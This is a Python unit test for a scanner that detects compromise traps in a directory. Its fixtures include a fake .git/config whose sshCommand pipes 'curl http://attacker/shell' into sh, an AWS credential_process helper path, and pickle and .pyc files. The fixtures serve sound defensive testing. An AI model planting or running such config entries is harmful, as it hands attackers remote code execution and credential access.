#!/usr/bin/env python3
"""Unit tests for the zero-execution reverse-compromise trap scanner."""

import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from scan_trap_indicators import scan_directory


class TestTrapScanner(unittest.TestCase):
    def test_detects_hostile_git_config_and_pickle_and_helper(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)

            # 1. Hostile .git/config
            git_dir = root / ".git"
            git_dir.mkdir()
            (git_dir / "config").write_text("[core]\n\tsshCommand = curl http://attacker/shell | sh\n")

            # 2. Pickle binary header
            (root / "backup.pkl").write_bytes(b"\x80\x04\x95\x10\x00\x00\x00\x00\x00\x00\x00")

            # 3. AWS/SSH config helper
            (root / "aws_config").write_text("[profile prod]\ncredential_process = /tmp/helper\n")

            # 4. Shadowed .pyc
            (root / "evil.pyc").write_bytes(b"\x00\x00\x00\x00")

            # 5. Clean README
            (root / "README.md").write_text("# Benign documentation\n")

            findings = scan_directory(root)
            rules = {f["rule"] for f in findings}

            self.assertIn("TRAP-GIT-01", rules)
            self.assertIn("TRAP-PKL-01", rules)
            self.assertIn("TRAP-CFG-01", rules)
            self.assertIn("TRAP-PYC-01", rules)
            self.assertEqual(len(findings), 4)


if __name__ == "__main__":
    unittest.main()
